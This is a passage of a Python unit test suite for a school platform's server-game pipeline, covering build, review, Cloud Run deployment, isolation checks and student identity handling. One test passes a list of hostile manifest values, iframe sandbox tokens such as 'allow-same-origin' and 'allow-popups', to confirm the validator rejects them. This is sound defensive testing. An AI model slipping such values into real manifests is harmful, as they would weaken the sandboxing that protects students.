        for status in ("FAILURE", "TIMEOUT", "CANCELLED"):
            with self.subTest(status=status):
                submitted = self.publish()
                self.cloud_client.build_status = status
                self.service.build_submission(self.teacher_reviewer, submitted["id"])
                view = self.service.check_build(self.teacher_reviewer, submitted["id"])
                self.assertEqual(view["status"], "build_failed")
                self.assertFalse(view["build"]["success"])
                self.assertEqual(view["build"]["error_code"], "BUILD_NOT_SUCCESSFUL")
                self.assertEqual(view["build"]["cloud_status"], status)
                self.assertEqual(self.build_context_objects(), [])

    def test_build_failed_submission_can_be_built_again(self):
        submitted = self.publish()
        self.cloud_client.build_status = "FAILURE"
        self.build_and_finish(submitted["id"])
        self.assertEqual(self.service._load_submission(submitted["id"])[1]["status"], "build_failed")
        self.cloud_client.build_status = "SUCCESS"
        view = self.service.build_submission(self.teacher_reviewer, submitted["id"])
        self.assertEqual(view["status"], "building")
        self.assertIsNone(view["build"]["success"])
        self.assertNotIn("error_code", view["build"])
        self.assertEqual(len(self.cloud_client.build_posts()), 2)
        self.assertEqual(self.service.check_build(self.teacher_reviewer, submitted["id"])["status"], "built")
        with self.assertRaises(IdentityError) as context:
            self.service.build_submission(self.teacher_reviewer, submitted["id"])
        self.assertEqual(context.exception.code, "SUBMISSION_NOT_PENDING_BUILD")

    def test_build_status_permissions(self):
        submitted = self.publish()
        self.service.build_submission(self.teacher_reviewer, submitted["id"])
        other = {"id": "other-teacher", "role": "teacher"}
        with self.assertRaises(IdentityError) as context:
            self.service.check_build(other, submitted["id"])
        self.assertEqual(context.exception.status, 403)
        with self.assertRaises(IdentityError) as context:
            self.service.check_build(None, submitted["id"])
        self.assertEqual(context.exception.status, 403)
        with self.assertRaises(IdentityError) as context:
            self.service.build_submission(None, submitted["id"])
        self.assertEqual(context.exception.status, 403)
        with self.assertRaises(IdentityError) as context:
            self.service.build_submission(self.teacher_author, submitted["id"])
        self.assertEqual(context.exception.status, 403)

    def test_check_build_cloud_error_leaves_status_building(self):
        submitted = self.publish()
        self.service.build_submission(self.teacher_reviewer, submitted["id"])
        original = self.cloud_client.request
        def broken(host, path, method="GET", payload=None):
            if method == "GET" and "/builds/" in path:
                raise IdentityError("클라우드 게임 작업을 완료하지 못했습니다.", 502, "SERVER_GAME_CLOUD_ERROR")
            return original(host, path, method, payload)
        self.cloud_client.request = broken
        with self.assertRaises(IdentityError) as context:
            self.service.check_build(self.teacher_reviewer, submitted["id"])
        self.assertEqual(context.exception.code, "SERVER_GAME_CLOUD_ERROR")
        self.assertEqual(self.service._load_submission(submitted["id"])[1]["status"], "building")
        self.assertEqual(len(self.build_context_objects()), 1)

    def test_build_without_build_id_fails_and_removes_context(self):
        submitted = self.publish()
        self.cloud_client.omit_build_id = True
        with self.assertRaises(IdentityError) as context:
            self.service.build_submission(self.teacher_reviewer, submitted["id"])
        self.assertEqual(context.exception.code, "BUILD_ID_MISSING")
        self.assertEqual(context.exception.status, 502)
        stored = self.service._load_submission(submitted["id"])[1]
        self.assertEqual(stored["status"], "build_failed")
        self.assertEqual(stored["build"]["error_code"], "BUILD_ID_MISSING")
        self.assertEqual(self.build_context_objects(), [])

    def test_deploy_start_then_check_finishes_and_opens_iam(self):
        submitted = self.publish()
        self.build_and_finish(submitted["id"])
        self.service.approve_submission(self.teacher_reviewer, submitted["id"])
        self.cloud_client.run_operation = {"done": False}
        started = self.service.deploy_submission(self.teacher_reviewer, submitted["id"])
        self.assertEqual(started["status"], "deploying")
        stored = self.service._load_submission(submitted["id"])[1]
        self.assertTrue(stored["deployment_operation"])
        self.assertFalse(any(r["path"].endswith(":setIamPolicy") for r in self.cloud_client.requests))
        self.assertEqual([w for w in self.cloud_client.waits if w["host"] == "run.googleapis.com"], [])
        running = self.service.check_deploy(self.teacher_reviewer, submitted["id"])
        self.assertEqual(running["status"], "deploying")
        self.assertEqual(running["deploy_progress"], "running")
        self.cloud_client.run_operation = {"done": True}
        finished = self.service.check_deploy(self.teacher_reviewer, submitted["id"])
        self.assertEqual(finished["status"], "deployed")
        self.assertTrue(finished["deployment"]["cloud_run_url"].startswith("https://"))
        self.assertTrue(any(r["path"].endswith(":setIamPolicy") for r in self.cloud_client.requests))
        self.assertEqual(self.service.check_deploy(self.teacher_reviewer, submitted["id"])["status"], "deployed")

    def test_deploy_accepts_service_in_the_shape_cloud_run_returns(self):
        """Cloud Run omits minInstanceCount 0, writes cpu "1.0" as "1" and may return full network names."""
        submitted = self.publish()
        self.build_and_finish(submitted["id"])
        self.service.approve_submission(self.teacher_reviewer, submitted["id"])
        self.cloud_client.run_operation = {"done": False}
        self.service.deploy_submission(self.teacher_reviewer, submitted["id"])
        create = next(r for r in self.cloud_client.requests if r["method"] == "POST" and "serviceId=" in r["path"])
        env_names = [item["name"] for item in create["payload"]["template"]["containers"][0].get("env", [])]
        self.assertNotIn("PORT", env_names)  # reserved by Cloud Run: a create carrying it is rejected (INVALID_ARGUMENT)
        self.assertIs(create["payload"]["template"]["containers"][0]["resources"]["cpuIdle"], True)
        base = create["path"].split("/services?")[0] + "/services/" + create["path"].split("serviceId=")[1]
        template = self.cloud_client.services[base]["template"]
        template["scaling"].pop("minInstanceCount")
        limits = template["containers"][0]["resources"]["limits"]
        limits["cpu"] = str(int(float(limits["cpu"]))) if float(limits["cpu"]).is_integer() else limits["cpu"]
        iface = template["vpcAccess"]["networkInterfaces"][0]
        iface["network"] = "projects/schoolclassscorecheck/global/networks/" + iface["network"]
        iface["subnetwork"] = "projects/schoolclassscorecheck/regions/us-central1/subnetworks/" + iface["subnetwork"]
        template["containers"][0]["resources"]["startupCpuBoost"] = False
        self.cloud_client.services[base].pop("invokerIamDisabled", None)  # Cloud Run omits false booleans
        self.cloud_client.run_operation = {"done": True}
        finished = self.service.check_deploy(self.teacher_reviewer, submitted["id"])
        self.assertEqual(finished["status"], "deployed")

    def test_deploy_still_rejects_a_service_whose_isolation_differs(self):
        submitted = self.publish()
        self.build_and_finish(submitted["id"])
        self.service.approve_submission(self.teacher_reviewer, submitted["id"])
        self.cloud_client.run_operation = {"done": False}
        self.service.deploy_submission(self.teacher_reviewer, submitted["id"])
        create = next(r for r in self.cloud_client.requests if r["method"] == "POST" and "serviceId=" in r["path"])
        base = create["path"].split("/services?")[0] + "/services/" + create["path"].split("serviceId=")[1]
        self.cloud_client.services[base]["template"]["vpcAccess"]["egress"] = "PRIVATE_RANGES_ONLY"
        self.cloud_client.run_operation = {"done": True}
        failed = self.service.check_deploy(self.teacher_reviewer, submitted["id"])
        self.assertEqual(failed["status"], "deploy_failed")
        self.assertEqual(failed["deployment_error"]["code"], "RUNTIME_CONFIGURATION_MISMATCH")

    def test_deploy_rejects_a_service_with_invoker_iam_disabled(self):
        submitted = self.publish()
        self.build_and_finish(submitted["id"])
        self.service.approve_submission(self.teacher_reviewer, submitted["id"])
        self.cloud_client.run_operation = {"done": False}
        self.service.deploy_submission(self.teacher_reviewer, submitted["id"])
        create = next(r for r in self.cloud_client.requests if r["method"] == "POST" and "serviceId=" in r["path"])
        base = create["path"].split("/services?")[0] + "/services/" + create["path"].split("serviceId=")[1]
        self.cloud_client.services[base]["invokerIamDisabled"] = True
        self.cloud_client.run_operation = {"done": True}
        failed = self.service.check_deploy(self.teacher_reviewer, submitted["id"])
        self.assertEqual(failed["status"], "deploy_failed")
        self.assertEqual(failed["deployment_error"]["code"], "RUNTIME_NOT_READY")

    def test_runtime_template_comparison_normalizes_only_cloud_run_formatting(self):
        expected = {
            "executionEnvironment": "EXECUTION_ENVIRONMENT_GEN2", "timeout": "300s", "maxInstanceRequestConcurrency": 80,
            "scaling": {"minInstanceCount": 0, "maxInstanceCount": 1},
            "vpcAccess": {"networkInterfaces": [{"network": "net", "subnetwork": "sub", "tags": ["thinkgrow-untrusted-game"]}],
                          "egress": "ALL_TRAFFIC"},
            "containers": [{"resources": {"limits": {"cpu": "1.0", "memory": "512Mi"}, "cpuIdle": True}}],
        }
        returned = copy.deepcopy(expected)
        returned["scaling"] = {"maxInstanceCount": 1}
        returned["containers"][0]["resources"] = {"limits": {"cpu": "1000m", "memory": "512Mi"}, "cpuIdle": True,
                                                  "startupCpuBoost": False}
        returned["vpcAccess"]["networkInterfaces"][0]["network"] = "projects/p/global/networks/net"
        self.assertTrue(runtime_template_matches(returned, expected))
        for change in (lambda t: t["scaling"].update(maxInstanceCount=3),
                       lambda t: t["containers"][0]["resources"]["limits"].update(memory="2Gi"),
                       lambda t: t["containers"][0]["resources"]["limits"].update(cpu="2"),
                       lambda t: t["containers"][0]["resources"].update(cpuIdle=False),
                       lambda t: t["vpcAccess"]["networkInterfaces"][0].update(tags=[]),
                       lambda t: t["vpcAccess"]["networkInterfaces"][0].update(subnetwork="other"),
                       lambda t: t.update(maxInstanceRequestConcurrency=1000),
                       lambda t: t.update(executionEnvironment="EXECUTION_ENVIRONMENT_GEN1")):
            bad = copy.deepcopy(returned)
            change(bad)
            self.assertFalse(runtime_template_matches(bad, expected))

    def test_deploy_operation_error_marks_failed_and_can_run_again(self):
        submitted = self.publish()
        self.build_and_finish(submitted["id"])
        self.service.approve_submission(self.teacher_reviewer, submitted["id"])
        self.cloud_client.run_operation = {"done": True, "error": {"code": 13}}
        self.service.deploy_submission(self.teacher_reviewer, submitted["id"])
        failed = self.service.check_deploy(self.teacher_reviewer, submitted["id"])
        self.assertEqual(failed["status"], "deploy_failed")
        self.assertEqual(failed["deployment_error"]["code"], "SERVER_GAME_OPERATION_FAILED")
        self.cloud_client.run_operation = {"done": True}
        again = self.service.deploy_submission(self.teacher_reviewer, submitted["id"])
        self.assertIn(again["status"], {"deploying", "deployed"})
        if again["status"] == "deploying":
            again = self.service.check_deploy(self.teacher_reviewer, submitted["id"])
        self.assertEqual(again["status"], "deployed")
        self.assertIsNone(self.service._load_submission(submitted["id"])[1].get("deployment_error"))

    def test_review_queue_lists_building_and_failed_builds(self):
        building = self.publish("2.0.0")
        failed = self.publish("2.1.0")
        self.service.build_submission(self.teacher_reviewer, building["id"])
        self.cloud_client.build_status = "FAILURE"
        self.build_and_finish(failed["id"])
        rows = {row["id"]: row["status"] for row in self.service.list_pending_submissions(self.teacher_reviewer)["submissions"]}
        self.assertEqual(rows[building["id"]], "building")
        self.assertEqual(rows[failed["id"]], "build_failed")

    def test_route_reports_service_errors_and_dispatches_status_checks(self):
        class MockSettings:
            public_origin = "https://school.example.com"

        class MockIdentity:
            def __init__(self, actor):
                self.actor = actor
            def session(self, cookie):
                return self.actor

        def call(path, service, body=None):
            handler = MockHttpHandler(command="POST", path=path, body=body or {})
            handled = dispatch_server_game_route(
                handler, path, settings=MockSettings(),
                identity_provider=lambda: MockIdentity(self.teacher_reviewer),
                server_game_service_provider=lambda: service)
            self.assertTrue(handled)
            return handler

        submitted = self.publish()
        self.service.build_submission(self.teacher_reviewer, submitted["id"])
        # An IdentityError keeps its own status, message and code.
        handler = call("/api/games/server-submissions/%s/build" % submitted["id"], self.service)
        self.assertEqual(handler.sent_status, 409)
        self.assertEqual(handler.sent_json["code"], "SUBMISSION_NOT_PENDING_BUILD")
        self.assertIn("빌드", handler.sent_json["error"])

        class Boom:
            def check_build(self, actor, submission_id):
                raise RuntimeError("synthetic failure")

        handler = call("/api/games/server-submissions/x/build-status", Boom())
        self.assertEqual(handler.sent_status, 500)
        self.assertEqual(handler.sent_json["code"], "UNKNOWN_ERROR")

        class Recorder:
            calls = []
            def check_build(self, actor, submission_id):
                self.calls.append(("build", submission_id))
                return {"status": "built"}
            def check_deploy(self, actor, submission_id):
                self.calls.append(("deploy", submission_id))
                return {"status": "deployed"}

        recorder = Recorder()
        handler = call("/api/games/server-submissions/abc/build-status", recorder)
        self.assertEqual((handler.sent_status, handler.sent_json), (200, {"status": "built"}))
        handler = call("/api/games/server-submissions/abc/deploy-status", recorder)
        self.assertEqual((handler.sent_status, handler.sent_json), (200, {"status": "deployed"}))
        self.assertEqual(recorder.calls, [("build", "abc"), ("deploy", "abc")])

    def test_realistic_v2_contract_teacher_version_isolation_and_live_pin(self):
        first = self.publish("2.0.0")
        # Cross-teacher installs now require an explicitly public marketplace
        # scope; submissions without a scope default to private.
        self.db.collection(SUBMISSION_COLLECTION).document(first["id"]).update({
            "visibility": "public", "rights_confirmed": True,
        })
        self.build_and_finish(first["id"])
        self.service.approve_submission(self.teacher_reviewer, first["id"])
        self.deploy_and_finish(first["id"])
        self.service.install_server_game(self.teacher_author, first["id"])
        installed = self.db.collection(MODULES_COLLECTION).document(self.install_id).get().to_dict()
        self.db.collection("gameRooms").document("quiz-battle-srv__" + self.class_id).update({"runtime_snapshot": installed})
        ticket = self.service.issue_game_session_ticket(self.student, "quiz-battle-srv", {"class_id": self.class_id})["ticket"]
        other = {"id": "other-teacher", "role": "teacher"}
        other_install = self.service.install_server_game(other, first["id"])
        other_doc = self.db.collection(MODULES_COLLECTION).document(other_install["install_id"]).get().to_dict()
        self.assertNotEqual(installed["service_name"], other_doc["service_name"])
        second = self.publish("2.1.0")
        self.build_and_finish(second["id"])
        self.service.approve_submission(self.teacher_reviewer, second["id"])
        self.deploy_and_finish(second["id"])
        self.service.install_server_game(self.teacher_author, second["id"])
        latest = self.db.collection(MODULES_COLLECTION).document(self.install_id).get().to_dict()
        self.assertNotEqual(installed["service_name"], latest["service_name"])
        claims = self.service.verify_game_session_ticket(ticket, expected_game_id="quiz-battle-srv", expected_class_id=self.class_id)
        self.assertEqual(claims["version"], "2.0.0")
        exchanged = self.service.exchange_gateway_ticket({"ticket": ticket})
        runtime = self.service.authorize_gateway({"session_id": exchanged["session_id"], "session": exchanged["session"]})
        self.assertEqual(runtime["origin"], installed["cloud_run_url"])
        self.service.rollback_server_game(self.teacher_author, self.install_id, {"target_version": "2.0.0"})
        restored = self.db.collection(MODULES_COLLECTION).document(self.install_id).get().to_dict()
        self.assertEqual(restored["cloud_run_url"], installed["cloud_run_url"])
        creates = [row for row in self.cloud_client.requests if row["host"] == "run.googleapis.com" and "serviceId=" in row["path"]]
        self.assertEqual(len(creates), 3)
        for row in creates:
            self.assertNotIn("apiVersion", row["payload"])
            self.assertNotIn("spec", row["payload"])
            self.assertEqual(row["payload"]["ingress"], "INGRESS_TRAFFIC_ALL")
            self.assertIs(row["payload"]["invokerIamDisabled"], False)
            self.assertEqual(row["payload"]["template"]["vpcAccess"]["networkInterfaces"][0]["tags"], ["thinkgrow-untrusted-game"])
        self.assertTrue(any(row["version"] == "v2" for row in self.cloud_client.waits))
        self.service.revoke_submission(self.teacher_reviewer, first["id"], {"reason": "합성 철회 시험"})
        with self.assertRaises(IdentityError) as error:
            self.service.authorize_gateway({"session_id": exchanged["session_id"], "session": exchanged["session"]})
        self.assertEqual(error.exception.code, "GAME_REVOKED")

    def test_pending_runtime_never_marked_deployed(self):
        submitted = self.publish()
        self.build_and_finish(submitted["id"])
        self.service.approve_submission(self.teacher_reviewer, submitted["id"])
        original = self.cloud_client.request
        def not_ready(host, path, method="GET", payload=None):
            result = original(host, path, method, payload)
            if host == "run.googleapis.com" and method == "GET" and ":" not in path:
                result["reconciling"] = True
            return result
        self.cloud_client.request = not_ready
        view = self.deploy_and_finish(submitted["id"])
        self.assertEqual(view["status"], "deploy_failed")
        self.assertEqual(view["deployment_error"]["code"], "RUNTIME_NOT_READY")
        self.assertEqual(self.service._load_submission(submitted["id"])[1]["status"], "deploy_failed")


    # --------------------------------------------------------------------------
    # 15. Contract v1 (GAME-V1)
    # --------------------------------------------------------------------------
    def test_contract_v1_identity_and_ui_manifest_validation(self):
        for identity in ("alias", "display_name"):
            with self.subTest(identity=identity):
                manifest = valid_server_manifest({"permissions": {"network_egress": "none", "identity": identity}})
                valid, reasons, _ = validate_server_manifest(manifest)
                self.assertTrue(valid, reasons)
                self.assertEqual(normalize_server_manifest(manifest)["permissions"]["identity"], identity)
        for bad in ("real_name", "DISPLAY_NAME", "", None, True, ["display_name"], {"mode": "display_name"}):
            with self.subTest(identity=bad):
                valid, reasons, _ = validate_server_manifest(
                    valid_server_manifest({"permissions": {"identity": bad}}))
                self.assertFalse(valid)
                self.assertTrue(any("permissions.identity" in r for r in reasons))

        ok_ui = [{}, {"modals": True}, {"pointer_lock": False, "fullscreen": True},
                 {"modals": True, "pointer_lock": True, "fullscreen": True, "downloads": True}]
        for ui in ok_ui:
            with self.subTest(ui=ui):
                valid, reasons, _ = validate_server_manifest(valid_server_manifest({"ui": ui}))
                self.assertTrue(valid, reasons)
                normalized = normalize_server_manifest(valid_server_manifest({"ui": ui}))["ui"]
                self.assertEqual(set(normalized), {"modals", "pointer_lock", "fullscreen", "downloads"})
                self.assertEqual({k for k, v in normalized.items() if v}, {k for k, v in ui.items() if v})
        hostile = [None, "allow-same-origin", ["modals"], True, 1,
                   {"same_origin": True}, {"allow-same-origin": True}, {"popups": True}, {"top_navigation": True},
                   {"modals": "true"}, {"modals": 1}, {"modals": "allow-same-origin"}, {"fullscreen": " allow-popups "},
                   {"downloads": ["allow-popups"]}, {"pointer_lock": None}, {"Modals": True}, {" modals": True}]
        for ui in hostile:
            with self.subTest(ui=ui):
                valid, reasons, _ = validate_server_manifest(valid_server_manifest({"ui": ui}))
                self.assertFalse(valid)
                self.assertTrue(any("ui" in r for r in reasons))
                # Even if something slipped through, normalization yields booleans only.
                self.assertTrue(all(v is True or v is False
                                    for v in normalize_server_manifest(valid_server_manifest({"ui": ui}))["ui"].values()))

    def test_contract_v1_old_manifest_normalizes_exactly_as_before(self):
        normalized = normalize_server_manifest(valid_server_manifest())
        self.assertNotIn("ui", normalized)
        self.assertEqual(normalized["permissions"], {
            "scope_required": True, "allowed_roles": ["teacher", "student"], "network_egress": "none"})
        self.assertEqual(list(normalized), ["manifest_version", "id", "name", "version", "author", "category",
                                            "description", "runtime", "endpoints", "transports", "permissions",
                                            "resources", "storage"])
        self.assertEqual(normalized["resources"]["timeout_seconds"], 120)
        self.assertEqual(normalized["resources"]["max_concurrency"], 80)

    def test_contract_v1_timeout_follows_transports_and_concurrency_cap_is_250(self):
        def check(transports, timeout):
            override = {"resources": {"timeout_seconds": timeout}}
            if transports is not None:
                override["transports"] = transports
            return validate_server_manifest(valid_server_manifest(override))

        for transports in (["http", "websocket"], ["wss"], ["HTTP", "WebSocket"]):
            with self.subTest(transports=transports):
                for timeout in (300, 301, 3600):
                    valid, reasons, _ = check(transports, timeout)
                    self.assertTrue(valid, (timeout, reasons))
                valid, reasons, _ = check(transports, 3601)
                self.assertFalse(valid)
                self.assertTrue(any("3600" in r for r in reasons))
                normalized = normalize_server_manifest(valid_server_manifest(
                    {"transports": transports, "resources": {"timeout_seconds": 3600}}))
                self.assertEqual(normalized["resources"]["timeout_seconds"], 3600)
        # SSE requests outlive a closed page until the timeout (2026-11-30), so any SSE game stays at 300.
        for transports in (None, ["http"], ["http", "https"], ["https", "sse"], ["http", "sse", "websocket"], ["SSE"]):
            with self.subTest(transports=transports):
                self.assertTrue(check(transports, 300)[0])
                for timeout in (301, 3600):
                    valid, reasons, _ = check(transports, timeout)
                    self.assertFalse(valid)
                    self.assertTrue(any("300" in r for r in reasons))
        for conc in (1, 100, 101, 250):
            with self.subTest(concurrency=conc):
                valid, reasons, _ = validate_server_manifest(valid_server_manifest({"resources": {"max_concurrency": conc}}))
                self.assertTrue(valid, reasons)
        for conc in (251, 1000):
            with self.subTest(concurrency=conc):
                valid, reasons, _ = validate_server_manifest(valid_server_manifest({"resources": {"max_concurrency": conc}}))
                self.assertFalse(valid)
                self.assertTrue(any("250" in r for r in reasons))
        # The rendered Cloud Run service carries the approved values.
        realtime = normalize_server_manifest(valid_server_manifest({
            "transports": ["http", "websocket"], "resources": {"timeout_seconds": 3600, "max_concurrency": 250}}))
        _, descriptor = render_server_game_template(
            "schoolclassscorecheck", "us-central1", "quiz", self.fixture_image, realtime)
        self.assertEqual(descriptor["spec"]["template"]["spec"]["timeoutSeconds"], 3600)
        self.assertEqual(descriptor["spec"]["template"]["spec"]["containerConcurrency"], 250)
        self.assertEqual(descriptor["spec"]["template"]["metadata"]["annotations"]["autoscaling.knative.dev/maxScale"], "1")
        service = v2_service(descriptor)
        self.assertEqual(service["template"]["timeout"], "3600s")
        self.assertEqual(service["template"]["maxInstanceRequestConcurrency"], 250)
        # An SSE game approved under the old 3600 cap is still deployed with 300.
        older = {"transports": ["http", "sse", "websocket"],
                 "resources": {"timeout_seconds": 3600, "max_concurrency": 80, "max_instances": 1}}
        _, descriptor = render_server_game_template(
            "schoolclassscorecheck", "us-central1", "quiz", self.fixture_image, older)
        self.assertEqual(descriptor["spec"]["template"]["spec"]["timeoutSeconds"], 300)
        self.assertEqual(deploy_timeout_seconds(older), 300)
        self.assertEqual(deploy_timeout_seconds({"transports": ["websocket"], "resources": {"timeout_seconds": 3600}}), 3600)
        self.assertEqual(deploy_timeout_seconds({"resources": {"timeout_seconds": 3600}}), 300)
        self.assertEqual(deploy_timeout_seconds({"transports": ["sse"], "resources": {"timeout_seconds": 120}}), 120)
        self.assertEqual(deploy_timeout_seconds({"transports": ["sse"], "resources": {"timeout_seconds": "x"}}), 300)

    def _v1_publish(self, version, manifest_override):
        files = valid_server_package_files({"version": version, **manifest_override})
        result = self.service.submit_server_game(self.teacher_author, {
            "package_base64": base64.b64encode(make_zip(files)).decode(), "privacy_confirmed": True})
        self.assertEqual(result["status"], "pending_review", result.get("inspection_reasons"))
        self.service.review_submission(self.teacher_reviewer, result["id"], {"decision": "approve_for_build"})
        self.build_and_finish(result["id"])
        return result["id"]

    def _set_operator(self, owner_id):
        ref = self.db.collection("gamePlatform").document("builtinProducts")
        if owner_id is None:
            ref.set({})
        else:
            ref.set({"owner_id": owner_id})

    def test_contract_v1_display_name_is_approved_only_for_operator_submissions(self):
        submission_id = self._v1_publish("3.0.0", {"permissions": {"identity": "display_name"}})
        detail = self.service.get_submission(self.teacher_reviewer, submission_id)
        self.assertEqual(detail["manifest"]["permissions"]["identity"], "display_name")
        for owner in (None, "", "   ", "someone-else", 7):
            with self.subTest(operator=owner):
                if owner is None:
                    self.db.collection("gamePlatform").document("builtinProducts").set({})
                else:
                    self.db.collection("gamePlatform").document("builtinProducts").set({"owner_id": owner})
                with self.assertRaises(IdentityError) as error:
                    self.service.approve_submission(self.teacher_reviewer, submission_id)
                self.assertEqual(error.exception.status, 409)
                self.assertEqual(error.exception.code, "SERVER_GAME_IDENTITY_OPERATOR_ONLY")
                self.assertIn("운영자", str(error.exception))
                self.assertEqual(self.service._load_submission(submission_id)[1]["status"], "built")
        # No config document at all.
        self.db.collection("gamePlatform").document("builtinProducts").delete()
        with self.assertRaises(IdentityError) as error:
            self.service.approve_submission(self.teacher_reviewer, submission_id)
        self.assertEqual(error.exception.code, "SERVER_GAME_IDENTITY_OPERATOR_ONLY")
        # The review screen is told before approval whether the submitter is the operator.
        self.assertIs(self.service.get_submission(self.teacher_reviewer, submission_id)["owner_is_operator"], False)

        self._set_operator(self.teacher_author["id"])
        self.assertIs(self.service.get_submission(self.teacher_reviewer, submission_id)["owner_is_operator"], True)
        approved = self.service.approve_submission(self.teacher_reviewer, submission_id)
        self.assertEqual(approved["status"], "approved")
        self.assertEqual(approved["approval"]["permissions"]["identity"], "display_name")
        self.assertEqual(approved["approval"]["permissions"]["ui"],
                         {"modals": False, "pointer_lock": False, "fullscreen": False, "downloads": False})

        # An alias game by a non-operator is approved as before, with the defaults recorded.
        self._set_operator("someone-else")
        alias_id = self._v1_publish("3.1.0", {"ui": {"modals": True, "fullscreen": True}})
        approved = self.service.approve_submission(self.teacher_reviewer, alias_id)
        self.assertEqual(approved["approval"]["permissions"]["identity"], "alias")
        self.assertEqual(approved["approval"]["permissions"]["ui"],
                         {"modals": True, "pointer_lock": False, "fullscreen": True, "downloads": False})
        detail = self.service.get_submission(self.teacher_reviewer, alias_id)
        self.assertEqual(detail["manifest"]["ui"]["fullscreen"], True)

    def _v1_live_room(self, submission_id):
        self.deploy_and_finish(submission_id)
        self.service.install_server_game(self.teacher_author, submission_id)
        installed = self.db.collection(MODULES_COLLECTION).document(self.install_id).get().to_dict()
        room_ref = self.db.collection("gameRooms").document("quiz-battle-srv__" + self.class_id)
        room_ref.update({"runtime_snapshot": {key: installed.get(key) for key in (
            "id", "runtime_type", "owner_id", "source_module_id", "submission_id", "version",
            "image_digest", "service_name", "cloud_run_url", "endpoints", "permissions", "identity", "ui")}})
        return installed

    def _v1_enter(self, actor):
        ticket = self.service.issue_game_session_ticket(actor, "quiz-battle-srv", {"class_id": self.class_id})["ticket"]
        session = self.service.exchange_gateway_ticket({"ticket": ticket})
        authorized = self.service.authorize_gateway({"session_id": session["session_id"], "session": session["session"]})
        return session, authorized

    def test_contract_v1_context_carries_alias_without_permission(self):
        from cloud.game_service import _sdk_alias
        self.db.collection("teachers").document(self.teacher_author["id"]).set({"name": "김선생"})
        self.db.collection("students").document(self.student["id"]).set({"name": "이학생"})
        submission_id = self._v1_publish("4.0.0", {"ui": {"pointer_lock": True}})
        self.service.approve_submission(self.teacher_reviewer, submission_id)
        installed = self._v1_live_room(submission_id)
        self.assertEqual(installed["identity"], "alias")
        self.assertEqual(installed["ui"], {"modals": False, "pointer_lock": True, "fullscreen": False, "downloads": False})
        session, student = self._v1_enter(self.student)
        self.assertEqual(student["context"]["display_name"], _sdk_alias("synthetic-run", self.student["id"]))
        self.assertTrue(student["context"]["display_name"].startswith("플레이어-"))
        self.assertEqual(list(student["context"]), ["actor_id", "role", "game_id", "class_id", "room_code",
                                                    "run_id", "version", "display_name"])
        self.assertEqual(student["ui"]["pointer_lock"], True)
        self.assertEqual(session["ui"]["pointer_lock"], True)
        _, teacher = self._v1_enter(self.teacher_author)
        self.assertEqual(teacher["context"]["display_name"], "선생님")
        self.assertNotIn("김선생", json.dumps(teacher, ensure_ascii=False))
        self.assertNotIn("이학생", json.dumps(student, ensure_ascii=False))

    def test_contract_v1_context_carries_real_name_with_approved_permission(self):
        self._set_operator(self.teacher_author["id"])
        self.db.collection("teachers").document(self.teacher_author["id"]).set({"name": "김선생"})
        long_name = "이\n학\r생\x00​ " + "가" * 60
        self.db.collection("students").document(self.student["id"]).set({"name": long_name})
        submission_id = self._v1_publish("5.0.0", {"permissions": {"identity": "display_name"}})
        self.service.approve_submission(self.teacher_reviewer, submission_id)
        installed = self._v1_live_room(submission_id)
        self.assertEqual(installed["identity"], "display_name")
        _, teacher = self._v1_enter(self.teacher_author)
        self.assertEqual(teacher["context"]["display_name"], "김선생")
        _, student = self._v1_enter(self.student)
        name = student["context"]["display_name"]
        self.assertEqual(name, ("이학생" + "가" * 60)[:40])
        self.assertEqual(len(name), 40)
        header = base64.urlsafe_b64encode(json.dumps(student["context"]).encode("utf-8")).decode().rstrip("=")
        self.assertEqual(json.loads(base64.urlsafe_b64decode(header + "==").decode("utf-8"))["display_name"], name)
        # A student without a roster name falls back to the alias, never an empty name.
        self.db.collection("students").document(self.student["id"]).set({"name": " \n\t "})
        _, student = self._v1_enter(self.student)
        self.assertTrue(student["context"]["display_name"].startswith("플레이어-"))

        # Execution trusts the approval record: a snapshot claiming display_name for an
        # alias approval (or a manifest edited after approval) still yields the alias.
        source_ref = self.db.collection(SUBMISSION_COLLECTION).document(submission_id)
        approval = source_ref.get().to_dict()["approval"]
        source_ref.update({"approval": {**approval, "permissions": {**approval["permissions"], "identity": "alias"}},
                           "manifest": {**source_ref.get().to_dict()["manifest"],
                                        "permissions": {"identity": "display_name"}}})
        self.db.collection("students").document(self.student["id"]).set({"name": "이학생"})
        _, student = self._v1_enter(self.student)
        self.assertTrue(student["context"]["display_name"].startswith("플레이어-"))
        _, teacher = self._v1_enter(self.teacher_author)
        self.assertEqual(teacher["context"]["display_name"], "선생님")

    def test_contract_v1_old_room_snapshot_and_session_get_alias(self):
        # The fixture room predates contract v1: no identity/ui in its snapshot.
        session, authorized = self._v1_enter(self.student)
        self.assertTrue(authorized["context"]["display_name"].startswith("플레이어-"))
        self.assertEqual(session["ui"], {"modals": False, "pointer_lock": False, "fullscreen": False, "downloads": False})
        # A session record written before contract v1 has no stored name.
        ref = self.db.collection("serverGameSessions").document(session["session_id"])
        record = ref.get().to_dict()
        record.pop("display_name")
        ref.set(record)
        again = self.service.authorize_gateway({"session_id": session["session_id"], "session": session["session"]})
        self.assertEqual(again["context"]["display_name"], authorized["context"]["display_name"])

    def test_contract_v1_real_name_lookup_matches_engine_bridge(self):
        calls = []

        class StubIdentity:
            def _teacher_profile(self, uid):
                calls.append(("teacher", uid))
                return {"id": "teacher_kim", "role": "teacher", "name": "김선생"}

            def _student_profile(self, student_id):
                calls.append(("student", student_id))
                return {"id": student_id, "role": "student", "name": "이학생"}, "uid-" + student_id

        self.db.collection("teachers").document("teacher_kim").set({"uid": "teacher_kim_uid", "name": "다른 이름"})
        service = ServerGameService(self.db, self.bucket, StubIdentity(), session_secret=self.session_secret)
        self.assertEqual(service._real_name("teacher_kim", "teacher"), "김선생")
        self.assertEqual(service._real_name("student_lee", "student"), "이학생")
        self.assertEqual(calls, [("teacher", "teacher_kim_uid"), ("student", "student_lee")])

    def _state_room(self, submission_id):
        self.service.approve_submission(self.teacher_reviewer, submission_id)
        self.deploy_and_finish(submission_id)
        self.service.install_server_game(self.teacher_author, submission_id)
        installed = self.db.collection(MODULES_COLLECTION).document(self.install_id).get().to_dict()
        self.db.collection("gameRooms").document("quiz-battle-srv__" + self.class_id).update({"runtime_snapshot": {
            key: installed.get(key) for key in (
                "id", "runtime_type", "owner_id", "source_module_id", "submission_id", "version", "image_digest",
                "service_name", "cloud_run_url", "endpoints", "permissions", "identity", "ui", "storage")}})
        return installed

    def test_state_grant_only_for_persisting_games_and_key_survives_new_version(self):
        from cloud.server_game_state import verify_state_token
        # The fixture room has no storage flags: no state keeping, the answer is as before plus state None.
        _, authorized = self._v1_enter(self.student)
